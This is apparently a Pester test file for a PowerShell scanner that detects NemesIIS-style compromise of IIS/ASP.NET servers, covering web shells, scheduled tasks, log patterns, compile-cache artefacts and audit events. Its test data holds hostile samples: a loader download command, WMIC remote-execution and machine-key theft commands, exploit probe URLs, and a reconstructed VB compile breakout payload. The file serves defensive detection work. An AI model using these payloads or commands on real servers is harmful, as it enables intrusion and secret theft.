            @{ Name = 'WinComponent'; Sev = 'High' };  @{ Name = 'WinWatchdog'; Sev = 'High' }
            @{ Name = 'MicrosoftEdgeUpdateTask1a2b'; Sev = 'High' }
            @{ Name = 'WindowsTask'; Sev = 'Medium' }
        ) {
            Get-IocTaskSeverity $Name | Should -Be $Sev
        }
        It 'ignores ordinary task <Name>' -ForEach @(
            @{ Name = 'MicrosoftEdgeUpdateTaskMachineCore' }; @{ Name = 'npp_' }; @{ Name = 'npp_updater' }; @{ Name = 'WinHost' }; @{ Name = 'Notepad++ update' }
        ) {
            Get-IocTaskSeverity $Name | Should -BeNullOrEmpty
        }
        It 'knows the Run values WinHost (Elastic) and suFvKXWtWck (Acronis TRU)' {
            $RunKeyIocNames | Should -Contain 'WinHost'
            $RunKeyIocNames | Should -Contain 'suFvKXWtWck'
        }
        It 'flags web shell name <Name>' -ForEach @(
            @{ Name = 'settings_prod_7f3a.aspx' }; @{ Name = 'nxw3b.aspx' }; @{ Name = 'inject_memshell.aspx' }; @{ Name = 'win_upd.aspx' }
            @{ Name = 'w1a2b3c4d.aspx' }; @{ Name = '_vti_a1b2c3.aspx' }; @{ Name = 'svc_a1B2c3.aspx' }
        ) {
            $Name | Should -Match $WebShellNameRx
        }
        It 'leaves ordinary page <Name> alone' -ForEach @(
            @{ Name = 'settings.aspx' }; @{ Name = 'settings_prod.aspx' }; @{ Name = 'win_update.aspx' }; @{ Name = 'default.aspx' }; @{ Name = 'xnxw3b.aspx' }
        ) {
            $Name | Should -Not -Match $WebShellNameRx
        }
        It 'finds a request to the same web shell names in the IIS log' {
            '2026-12-11 10:00:00 10.0.0.5 GET /nxw3b.aspx - 443 - 1.2.3.4 - 200' | Should -Match $LogPatterns['Web shell request'].Rx
            '2026-12-11 10:00:00 10.0.0.5 POST /aspnet_client/settings_prod_a1.aspx - 443 - 1.2.3.4 - 200' | Should -Match $LogPatterns['Web shell request'].Rx
            '2026-12-11 10:00:00 10.0.0.5 GET /xnxw3b.aspx - 443 - 1.2.3.4 - 200' | Should -Not -Match $LogPatterns['Web shell request'].Rx
        }
        It 'treats ARTEX-FLEET status lines as ARTEX markers (Cynet): <Cmd>' -ForEach @(
            @{ Cmd = 'cmd /c echo ARTEX-FLEET-DL|ok' }; @{ Cmd = 'echo ARTEX-FLEET-PROC|NOT_FOUND' }
        ) {
            (Get-CommandRuleMatch $Cmd $true).RuleId | Should -Be 'NEM-ARTEX-001'
        }
        It 'does not treat the words "ARTEX fleet" as a marker' {
            Get-CommandRuleMatch 'notepad "ARTEX fleet notes.txt"' $true | Should -BeNullOrEmpty
        }
        It 'finds marker <Text>' -ForEach @(
            @{ Text = 'cmd /c echo NMSXMARK' }
            @{ Text = 'cmd /c "set __NEM_1=1"' }
            @{ Text = 'echo __NO_WEBCONFIG__' }
            @{ Text = 'powershell -c "[System.Web.Configuration.WebConfigurationManager]::GetSection(\"system.web/machineKey\")"' }
        ) {
            Test-CmdIoc $Text | Should -BeTrue
        }
        It 'counts GetSection("system.web/machineKey") as machine-key theft' {
            'WebConfigurationManager.GetSection("system.web/machineKey")' | Should -Match $Harvest['ASP.NET machine keys']
        }
        It 'matches the iis-scan/1.0 User-Agent (Lupovis) as a scanner tool' {
            'iis-scan/1.0' | Should -Match $ScannerUaRx
            'Mozilla/5.0 (Windows NT 10.0)' | Should -Not -Match $ScannerUaRx
        }
        It 'rates the set /a math check High only from the web server' {
            'cmd /c set /a 1234+5678' | Should -Match $Harvest['Execution check (set /a)']
            'cmd /c set /a counter+1' | Should -Not -Match $Harvest['Execution check (set /a)']
            Get-HarvestSeverity 'Execution check (set /a)' $true  | Should -Be 'High'
            Get-HarvestSeverity 'Execution check (set /a)' $false | Should -Be 'Info'
        }
    }

    Context '#16 activity started outside w3wp.exe (Lupovis, Elastic)' {
        It 'finds <Text>' -ForEach @(
            @{ Text = 'wmic process call create "C:\ProgramData\x.exe"' }
            @{ Text = 'wmic /node:10.0.0.5 process call create "cmd /c whoami"' }
            @{ Text = 'powershell -nop -ep bypass -c "([wmiclass]''Win32_Process'').Create(''C:\x.exe'')"' }
            @{ Text = 'cmd /c netsh winhttp show proxy' }
            @{ Text = 'robocopy "\\fs01\Company" NULL /L /S /NJH /NDL /NFL /NC /BYTES /R:0 /W:0' }
            @{ Text = 'fsutil file createnew C:\Windows\Temp\t40.bin 41943040' }
        ) {
            $Text | Should -Match $Harvest['Remote execution and egress checks']
        }
        It 'leaves everyday commands alone: <Text>' -ForEach @(
            @{ Text = 'wmic process list brief' }; @{ Text = 'netsh winhttp set proxy proxy01:8080' }
            @{ Text = 'robocopy C:\data D:\backup /MIR' }; @{ Text = 'fsutil fsinfo drives' }
        ) {
            $Text | Should -Not -Match $Harvest['Remote execution and egress checks']
        }
        It 'rates them Medium, or High when the web server started them' {
            Get-HarvestSeverity 'Remote execution and egress checks' $false | Should -Be 'Medium'
            Get-HarvestSeverity 'Remote execution and egress checks' $true  | Should -Be 'High'
        }
        It 'rates an indicator command High whatever started it' {
            Get-WebChildSeverity 'C:\ProgramData\MSAgent\pl\npp_ab12c\notepad++.exe' 'notepad++.exe C:\Windows\Temp\nemesis_collect.ps1' | Should -Be 'High'
        }
    }
}

Describe '2.3.1 Arctic Wolf indicators and log-rule fixes' {
    Context 'Arctic Wolf first-hand network indicators and hashes' {
        It 'lists the exploitation sources and the stage 1 host' {
            foreach ($ip in '211.167.38.218', '211.167.38.226', '130.94.37.220') { $IocIPs | Should -Contain $ip }
        }
        It 'leaves out an IP without a role, shared Cloudflare addresses and abused public services' {
            foreach ($ip in '186.190.215.154', '172.64.80.1', '172.67.170.157') { $IocIPs | Should -Not -Contain $ip }
            foreach ($d in 'webhook.site', 'ntfy.sh') { $IocDomains | Should -Not -Contain $d }
        }
        It 'lists the TdAgent loader, backdoor and marker-file hashes' {
            foreach ($h in '241e5259ce7f12e1b92d8cd6c60496ddd027bbb089955830415a561a1bb1119f', '358484b3cd2d1c737197a8ece8b174d0c4a981154a95dc81aaead02e50c0a5c3',
                'a7ec1c094397b6c44e12d282254efd2c9e887cc3152a6ff22fd26c252db9b98c', '405b5839743f27d94390017b9c049eb370338f44cf4dc170a717a2d7d5aaa306',
                '9546cd1caad69b97165ff260f7b779deb39a2834f73bf689e197c4a5b9a2ba85') {
                $IocHashes.ContainsKey($h) | Should -BeTrue
            }
        }
        It 'credits Arctic Wolf in the catalogue' {
            $cat = Get-Content -Raw (Join-Path $PSScriptRoot '..\data\indicators.json') | ConvertFrom-Json
            foreach ($v in '211.167.38.218', '130.94.37.220', '241e5259ce7f12e1b92d8cd6c60496ddd027bbb089955830415a561a1bb1119f', 'WinNetCacheSvc', 'X-VulTriggered') {
                @($cat | Where-Object value -eq $v | Where-Object source_name -eq 'Arctic Wolf').Count | Should -Be 1
            }
        }
    }

    Context 'TdAgent backdoor on the host' {
        It 'rates the TdAgent task <Name> High' -ForEach @(@{ Name = 'WinNetCacheSvc' }, @{ Name = 'WinNetCacheSvcBoot' }) {
            Get-IocTaskSeverity $Name | Should -Be 'High'
        }
        It 'does not rate a similar task name' {
            Get-IocTaskSeverity 'WinNetCache' | Should -BeNullOrEmpty
        }
        It 'knows the TdAgent Run value' {
            $RunKeyIocNames | Should -Contain 'WinNetCacheSvc'
        }
        It 'knows the TdAgent files in Temp: <Name> is <Hit>' -ForEach @(
            @{ Name = 'nwt.exe'; Hit = $true }; @{ Name = 'tdup_trace.log'; Hit = $true }
            @{ Name = '.X83d322-u'; Hit = $true }; @{ Name = '.X19841f-u'; Hit = $true }
            @{ Name = 'nwt.exe.bak'; Hit = $false }; @{ Name = '.Xzz-u'; Hit = $false }
        ) {
            $Name -match $TempNameRegex | Should -Be $Hit
        }
        It 'finds the loader in <Text>' -ForEach @(
            @{ Text = 'powershell -c iwr http://x/nw2.exe -OutFile $env:TEMP\a.exe' }
            @{ Text = 'C:\ProgramData\nwt.exe --bypass' }
            @{ Text = 'powershell -File C:\Users\Public\7d7f94ffc8.ps1' }
        ) {
            Test-CmdIoc $Text | Should -BeTrue
        }
        It 'recognises a ransomware extension: <Name> is <Hit>' -ForEach @(
            @{ Name = 'orders.mdf.sorry'; Hit = $true }; @{ Name = 'report.docx.tmpab'; Hit = $true }
            @{ Name = 'orders.mdf.wxx'; Hit = $true }; @{ Name = 'sorry.txt'; Hit = $false }; @{ Name = 'x.tmpabc'; Hit = $false }
        ) {
            $Name -match $RansomExtRx | Should -Be $Hit
        }
    }

    Context 'web shells, probe paths and exploit headers' {
        It 'rates the written web shells by exact name: <Name> is <Hit>' -ForEach @(
            @{ Name = 'resp1a2b3.aspx'; Hit = $true }; @{ Name = 'nms_k7p.aspx'; Hit = $true }
            @{ Name = 'resp1a2b4.aspx'; Hit = $false }; @{ Name = 'ant.aspx'; Hit = $false }
        ) {
            $Name -match $WebShellNameRx | Should -Be $Hit
        }
        It 'reports requests for the written web shells High' {
            '2026-12-09 10:00:00 10.0.0.5 GET /uploads/nms_k7p.aspx - 443 - 1.2.3.4 - 200' | Should -Match $LogPatterns['Web shell request'].Rx
        }
        It 'treats ant.aspx (reported, one vendor) as Medium: <Text> is <Hit>' -ForEach @(
            @{ Text = '2026-12-09 10:00:00 10.0.0.5 POST /ant.aspx - 80 - 1.2.3.4 - 200'; Hit = $true }
            @{ Text = '2026-12-09 10:00:00 10.0.0.5 GET /plant.aspx - 80 - 1.2.3.4 - 200'; Hit = $false }
            @{ Text = '2026-12-09 10:00:00 10.0.0.5 GET /antenna.aspx - 80 - 1.2.3.4 - 200'; Hit = $false }
        ) {
            $p = $LogPatterns['AntSword shell request ant.aspx (single vendor)']
            $p.Sev | Should -Be 'Medium'
            $Text -match $p.Rx | Should -Be $Hit
            'ant.aspx' | Should -Match $ReportedShellNameRx
            'plant.aspx' | Should -Not -Match $ReportedShellNameRx
        }
        It 'reports the exploit probe path <Path>' -ForEach @(
            @{ Path = '/nemesiis-probe.aspx' }; @{ Path = '/NonexistantProbe.aspx.js' }; @{ Path = '/Probe.ashx' }; @{ Path = '/iisstart.htm.js' }
        ) {
            $p = $LogPatterns['Exploit probe path (Arctic Wolf)']
            $p.Sev | Should -Be 'Medium'
            "2026-12-09 10:00:00 10.0.0.5 GET $Path - 80 - 1.2.3.4 - 404" | Should -Match $p.Rx
        }
        It 'leaves the normal IIS start page alone' {
            '2026-12-09 10:00:00 10.0.0.5 GET /iisstart.htm - 80 - 1.2.3.4 - 200' | Should -Not -Match $LogPatterns['Exploit probe path (Arctic Wolf)'].Rx
        }
        It 'reports the public PoC markers in a URL: <Text>' -ForEach @(
            @{ Text = '2026-12-09 10:00:00 10.0.0.5 GET /x/r.Headers(%22X-VulTriggered%22)=%22True%22/default.aspx - 80 - 1.2.3.4 - 500' }
            @{ Text = '2026-12-09 10:00:00 10.0.0.5 GET /x/AddHeader(%22X-Marker%22,%22hackedhacked%22)/default.aspx - 80 - 1.2.3.4 - 500' }
        ) {
            $p = $LogPatterns['Public PoC marker in the URL']
            $p.Sev | Should -Be 'High'
            $Text | Should -Match $p.Rx
            $Text | Should -Match $ExploitRx
        }
        It 'reads the Arctic Wolf exploit headers when the site logs them' {
            foreach ($h in 'sc(x-vultriggered)', 'x-proof', 'sc(x-proof)', 'x-whoami', 'sc(x-whoami)', 'x-out', 'sc(x-out)') { $ImplantHeaderFields | Should -Contain $h }
        }
        It 'leaves out X-Rid, a request-id name applications use' {
            $ImplantHeaderFields | Should -Not -Contain 'x-rid'
        }
    }

    Context 'log rules from a community query, checked against Arctic Wolf' {
        It 'finds VB source in the URL: <Text>' -ForEach @(
            @{ Text = 'GET /x/HttpContext.Current.Request.Headers/a.aspx - 80' }
            @{ Text = 'GET /x/R(__ctrl)/a.aspx - 80' }
        ) {
            $Text | Should -Match $LogPatterns['VB source in the URL'].Rx
        }
        It 'finds any VB directive in the URL: <Text> is <Hit>' -ForEach @(
            @{ Text = 'GET /a/%23If%20X=1/b 200'; Hit = $true }
            @{ Text = 'GET /a/%23End%20If/b 200'; Hit = $true }
            @{ Text = 'GET /a/#EndIf/b 200'; Hit = $true }
            @{ Text = 'GET /a/%23ExternalSource(%22x%22,1)/b 200'; Hit = $true }
            @{ Text = 'GET /a/#Const+P=1/b 200'; Hit = $true }
            @{ Text = 'GET /a/%23Iframe/b 200'; Hit = $false }
            @{ Text = 'GET /search.aspx q=%23Ifs 200'; Hit = $false }
        ) {
            $p = $LogPatterns['VB conditional compile in the URL']
            $p.Sev | Should -Be 'Medium'
            $Text -match $p.Rx | Should -Be $Hit
        }
        It 'reads a VB type suffix in the /:..,1) prefix: <Line>' -ForEach @(
            @{ Line = '2026-12-12 10:00:00 10.0.0.5 GET /:?,1S)/x - 443' }
            @{ Line = '2026-12-12 10:00:00 10.0.0.5 GET /:?,12L)/x - 443' }
            @{ Line = '2026-12-12 10:00:00 10.0.0.5 GET /:?,1US)/x - 443' }
        ) {
            $Line | Should -Match $QuoteRx
        }
        It 'reports a WinSxS or aspnet_webadmin path: <Text>' -ForEach @(
            @{ Text = 'GET /x/Windows/WinSxS/amd64_aspnet_webadmin_b03f/logon.aspx - 80' }
            @{ Text = 'GET /..%5cWindows%5cWinSxS%5cx%5chandler.ashx - 80' }
            @{ Text = 'GET /WinSxS/x/default.aspx - 80' }
        ) {
            $p = $LogPatterns['WinSxS or aspnet_webadmin path (public PoC)']
            $p.Sev | Should -Be 'High'
            $Text | Should -Match $p.Rx
            $Text | Should -Match $ExploitRx
        }
        It 'reports three dots before a backslash: <Text>' -ForEach @(
            @{ Text = 'GET /...\x.aspx - 80' }; @{ Text = 'GET /...%5cx.aspx - 80' }
        ) {
            $Text | Should -Match $LogPatterns['"..." path segment (3+ dots)'].Rx
        }
    }
}

Describe '2.4.0 finding NemesIIS evidence: compile cache, 4663, HTTPERR and archives, 1316' {
    BeforeAll {
        $script:Q = [string][char]0x201C; $script:LS = [string][char]0x2028
        # Generated VB source with the published breakout (Huntress YARA rule NemesIIS_VB_CodeDOM_Breakout), marker changed.
        $script:BreakoutVb = "#ExternalSource(`"C:\Windows\WinSxS\amd64_aspnet_webadmin_b03f\default.aspx`",1)`r`n" +
            "Dim x = ${Q}a${Q},1)${LS}#If P=0`r`nEnd Sub`r`nShared Sub New`r`nDim r=HttpContext.Current.Response`r`n" +
            "r.Headers(${Q}X-Other${Q})=${Q}1${Q}`r`nr.End`r`nEnd Sub`r`nSub R(__ctrl)`r`n#Const P=1`r`n#EndIf"
    }

    Context '#8 exploit structure in the ASP.NET compile cache (Huntress, Elastic)' {
        It 'finds the breakout in generated VB source (<Enc>)' -ForEach @(@{ Enc = 'UTF8' }, @{ Enc = 'Unicode' }) {
            Test-BreakoutSource ([Text.Encoding]::$Enc.GetBytes($BreakoutVb)) | Should -BeTrue
        }
        It 'needs the line separator, a curly quote and two repair statements: <Case>' -ForEach @(
            @{ Case = 'no line separator'; Text = { $BreakoutVb.Replace($LS, ' ') } }
            @{ Case = 'no curly quote'; Text = { $BreakoutVb.Replace($Q, '"') } }
            @{ Case = 'one repair statement'; Text = { $BreakoutVb.Replace('#If P=0', '').Replace('Sub R(__ctrl)', '').Replace('#Const P=1', '') } }
            @{ Case = 'no carrier'; Text = { $BreakoutVb.Replace('aspnet_webadmin', 'app') } }
        ) {
            Test-BreakoutSource ([Text.Encoding]::UTF8.GetBytes((& $Text))) | Should -BeFalse
        }
        It 'leaves ordinary generated source alone' {
            $vb = "#ExternalSource(`"C:\inetpub\wwwroot\default.aspx`",12)`r`nPublic Class default_aspx`r`nEnd Class"
            Test-BreakoutSource ([Text.Encoding]::UTF8.GetBytes($vb)) | Should -BeFalse
        }
        It 'finds the breakout in the virtualPath of a .compiled record: <Case>' -ForEach @(
            @{ Case = 'XML-escaped quote'; Vp = "/x/:&quot;,1)$([char]0x2028)Shared Sub New:HttpContext.Current.Response.Write(1)"; Api = 'HTTP response API' }
            @{ Case = 'curly quote, type suffix'; Vp = "/x/:$([char]0x201D),1S)$([char]0x2028)$([char]0x2028)Shared Sub New:Environment.MachineName"; Api = 'Environment.MachineName' }
            @{ Case = 'escaped line feed'; Vp = '/x/:&quot;,1)&#xA;Process.Start(1)'; Api = 'Process.Start' }
        ) {
            $xml = "<?xml version=`"1.0`" encoding=`"utf-8`"?>`r`n<preserve resultType=`"3`" virtualPath=`"$Vp`" hash=`"1`" assembly=`"App_Web_default.aspx.1d048950.bdd2djhb`" />"
            $r = @(Get-CompiledBreakout $xml)
            $r[0] | Should -Be 'VB directive closure and line break in virtualPath'
            $r | Should -Contain $Api
        }
        It 'leaves an ordinary .compiled record alone' {
            Get-CompiledBreakout '<preserve resultType="3" virtualPath="/shop/default.aspx" hash="1" assembly="App_Web_x" />' | Should -BeNullOrEmpty
            Get-CompiledBreakout '<preserve resultType="3" virtualPath="/a/&quot;,1)/b.aspx" hash="1" />' | Should -BeNullOrEmpty
        }
        It 'reads a custom compilation tempDirectory from config files' {
            $a = Join-Path $TestDrive 'a.config'; $b = Join-Path $TestDrive 'b.config'
            Set-Content -LiteralPath $a -Value '<configuration><system.web><compilation debug="false" tempDirectory="D:\SiteCache" /></system.web></configuration>'
            Set-Content -LiteralPath $b -Value '<configuration><system.web><compilation tempDirectory="%SystemDrive%\AspCache"></compilation></system.web></configuration>'
            $r = @(Get-CompilationTempDirs @($a, $b, (Join-Path $TestDrive 'missing.config')))
            $r | Should -Contain 'D:\SiteCache'
            $r | Should -Contain "$env:SystemDrive\AspCache"
            $r.Count | Should -Be 2
        }
    }

    Context '#10 file and registry auditing, event 4663 (Huntress)' {
        BeforeAll {
            $script:W3wp = 'C:\Windows\System32\inetsrv\w3wp.exe'
            $script:Vbc = 'C:\Windows\Microsoft.NET\Framework64\v4.0.30319\vbc.exe'
            $script:Tmp = 'C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Temporary ASP.NET Files\root\1a2b3c4d\5e6f7a8b'
        }
        It 'sees the carrier read' {
            Test-CarrierRead4663 @{ ProcessName = $W3wp; ObjectName = 'C:\Windows\WinSxS\amd64_aspnet_webadmin_b03f5f7f11d50a3a\default.aspx'; AccessList = '%%4416' } | Should -BeTrue
            Test-CarrierRead4663 @{ ProcessName = 'C:\Windows\explorer.exe'; ObjectName = 'C:\Windows\WinSxS\amd64_aspnet_webadmin_b03f5f7f11d50a3a\default.aspx'; AccessList = '%%4416' } | Should -BeFalse
        }
        It 'sees a compiler write: <Case> is <Hit>' -ForEach @(
            @{ Case = 'vbc writes App_Web dll'; P = 'vbc'; O = 'App_Web_default.aspx.1d048950.bdd2djhb.dll'; A = '%%4417'; Hit = $true }
            @{ Case = 'w3wp writes .vb'; P = 'w3wp'; O = 'App_Web_x.0.vb'; A = '%%4418'; Hit = $true }
            @{ Case = 'w3wp writes .cmdline'; P = 'w3wp'; O = 'abc.cmdline'; A = '%%4417'; Hit = $true }
            @{ Case = 'a read'; P = 'vbc'; O = 'App_Web_x.dll'; A = '%%4416'; Hit = $false }
            @{ Case = 'another process'; P = 'notepad'; O = 'App_Web_x.dll'; A = '%%4417'; Hit = $false }
        ) {
            $proc = @{ vbc = $Vbc; w3wp = $W3wp; notepad = 'C:\Windows\notepad.exe' }[$P]
            Test-CodegenWrite4663 @{ ProcessName = $proc; ObjectName = "$Tmp\$O"; AccessList = $A } | Should -Be $Hit
        }
        It 'does not count a write outside the compile cache' {
            Test-CodegenWrite4663 @{ ProcessName = $W3wp; ObjectName = 'C:\inetpub\wwwroot\App_Web_x.dll'; AccessList = '%%4417' } | Should -BeFalse
        }
        It 'sees a machine-key registry read by reg.exe or PowerShell: <Case> is <Hit>' -ForEach @(
            @{ Case = 'reg.exe query'; P = 'C:\Windows\System32\reg.exe'; T = 'Key'; A = '%%4416'; Hit = $true }
            @{ Case = 'PowerShell enumerate'; P = 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe'; T = 'Key'; A = '%%4419'; Hit = $true }
            @{ Case = 'w3wp reads its own keys'; P = 'C:\Windows\System32\inetsrv\w3wp.exe'; T = 'Key'; A = '%%4416'; Hit = $false }
            @{ Case = 'a file, not a key'; P = 'C:\Windows\System32\reg.exe'; T = 'File'; A = '%%4416'; Hit = $false }
        ) {
            Test-AspNetKeyRead4663 @{ ProcessName = $P; ObjectType = $T; ObjectName = '\REGISTRY\MACHINE\SOFTWARE\Microsoft\ASP.NET\4.0.30319.0\AutoGenKeys\S-1-5-82-1'; AccessList = $A } | Should -Be $Hit
        }
        It 'pairs a carrier read with a compile in the same logon session within 10 seconds: <Case> is <N>' -ForEach @(
            @{ Case = 'same session, 3 s later'; Logon = '0x3e7'; Sec = 3; N = 1 }
            @{ Case = '12 s later'; Logon = '0x3e7'; Sec = 12; N = 0 }
            @{ Case = 'another session'; Logon = '0x999'; Sec = 3; N = 0 }
            @{ Case = 'compile before the read'; Logon = '0x3e7'; Sec = -2; N = 0 }
        ) {
            $t = [datetime]'2026-12-09T10:00:00'
            $reads = @([pscustomobject]@{ Time = $t; LogonId = '0x3e7'; Object = 'carrier'; Process = 'w3wp' })
            $writes = @([pscustomobject]@{ Time = $t.AddSeconds($Sec); LogonId = $Logon; Object = 'App_Web_x.dll'; Process = 'vbc' })
            @(Find-CarrierThenCompile $reads $writes).Count | Should -Be $N
        }
    }

    Context '#11 HTTPERR and archived logs (Microsoft Learn, OffSeq)' {
        BeforeAll {
            $script:Hdr = '#Fields: date time s-ip cs-method cs-uri-stem cs-uri-query s-port c-ip sc-status sc-substatus sc-win32-status'
            $script:Line = '2026-12-09 10:00:01 10.0.0.5 GET /x/default.aspx - 80 38.107.226.234 500 0 0'
        }
        It 'puts HTTPERR in the folder ErrorLoggingDir names: <Dir>' -ForEach @(
            @{ Dir = ''; Want = { "$env:windir\System32\LogFiles\HTTPERR" } }
            @{ Dir = 'D:\Logs'; Want = { 'D:\Logs\HTTPERR' } }
            @{ Dir = '%SystemRoot%\Logs'; Want = { "$env:SystemRoot\Logs\HTTPERR" } }
        ) {
            Get-HttpErrDir $Dir | Should -Be (& $Want)
        }
        It 'lists .gz and .zip logs next to .log' {
            $root = Join-Path $TestDrive 'logs-ext'; New-Item -ItemType Directory $root | Out-Null
            foreach ($n in 'u_ex261209.log', 'u_ex261208.log.gz', 'old.zip', 'notes.txt') { Set-Content -LiteralPath (Join-Path $root $n) -Value 'x' }
            @((Get-BoundedFiles $root $LogExtensions).Files.Name | Sort-Object) | Should -Be @('old.zip', 'u_ex261208.log.gz', 'u_ex261209.log')
        }
        It 'reads a .gz log in memory' {
            $p = Join-Path $TestDrive 'u_ex261209.log.gz'
            $fs = [IO.File]::Create($p); $gz = [IO.Compression.GZipStream]::new($fs, [IO.Compression.CompressionMode]::Compress)
            $w = [IO.StreamWriter]::new($gz); $w.WriteLine($Hdr); $w.WriteLine($Line); $w.Dispose()
            $r = @(ConvertFrom-W3CLogFile $p)
            $r.Count | Should -Be 1
            $r[0].ClientIp | Should -Be '38.107.226.234'
        }
        It 'reads each .log entry of a .zip in memory' {
            $p = Join-Path $TestDrive 'logs.zip'
            $z = [IO.Compression.ZipFile]::Open($p, [IO.Compression.ZipArchiveMode]::Create)
            foreach ($n in 'W3SVC1/u_ex261209.log', 'httperr1.log', 'readme.txt') {
                $w = [IO.StreamWriter]::new($z.CreateEntry($n).Open()); $w.WriteLine($Hdr); $w.WriteLine($Line); $w.Dispose()
            }
            $z.Dispose()
            $items = @(Expand-LogArchive (Get-Item -LiteralPath $p))
            @($items.Name | Sort-Object) | Should -Be @('httperr1.log', 'u_ex261209.log')
            $w3c = $items | Where-Object Name -eq 'u_ex261209.log'
            $w3c.FullName | Should -Be "$p|W3SVC1/u_ex261209.log"
            $r = @(ConvertFrom-W3CLogFile $w3c.FullName)
            $r.Count | Should -Be 1
            $r[0].SourceFile | Should -Be "$p|W3SVC1/u_ex261209.log"
        }
        It 'passes a plain log through unchanged' {
            $f = Get-Item -LiteralPath (Join-Path $TestDrive 'u_ex261209.log.gz')
            (Expand-LogArchive $f).FullName | Should -Be $f.FullName
        }
        It 'records an unreadable archive instead of failing' {
            $p = Join-Path $TestDrive 'broken.zip'; Set-Content -LiteralPath $p -Value 'not a zip'
            $before = $LogReadIssues.Count
            { Expand-LogArchive (Get-Item -LiteralPath $p) } | Should -Not -Throw
            $LogReadIssues.Count | Should -Be ($before + 1)
        }
    }

    Context '#17 event 1316 grouped by source address (Elastic)' {
        BeforeAll {
            $script:T0 = [datetime]'2026-12-10T08:00:00'
            function New-Fail([string]$Ip, [double]$Hours) { [pscustomobject]@{ Ip = $Ip; Time = $T0.AddHours($Hours) } }
        }
        It 'gives one row per address with count, first and last' {
            $r = @(Group-ViewStateFailures @((New-Fail '203.0.113.7' 1), (New-Fail '203.0.113.7' 3), (New-Fail '203.0.113.7' 2)) $null)
            $r.Count | Should -Be 1
            $r[0].Count | Should -Be 3
            $r[0].First | Should -Be $T0.AddHours(1)
            $r[0].Last | Should -Be $T0.AddHours(3)
            $r[0].Severity | Should -Be 'Medium'
        }
        It 'rates a listed address High' {
            (@(Group-ViewStateFailures @(New-Fail '38.107.226.234' 1) $T0))[0].Severity | Should -Be 'High'
        }
        It 'rates failures within 24 hours after a key change Info, and later ones Medium: <Case>' -ForEach @(
            @{ Case = 'all within 24 h'; H = @(1, 5); Sev = 'Info' }
            @{ Case = 'still failing after 24 h'; H = @(1, 30); Sev = 'Medium' }
            @{ Case = 'before the change'; H = @(-2, 1); Sev = 'Medium' }
        ) {
            $ev = @($H | ForEach-Object { New-Fail '203.0.113.9' $_ })
            (@(Group-ViewStateFailures $ev $T0))[0].Severity | Should -Be $Sev
        }
    }
}
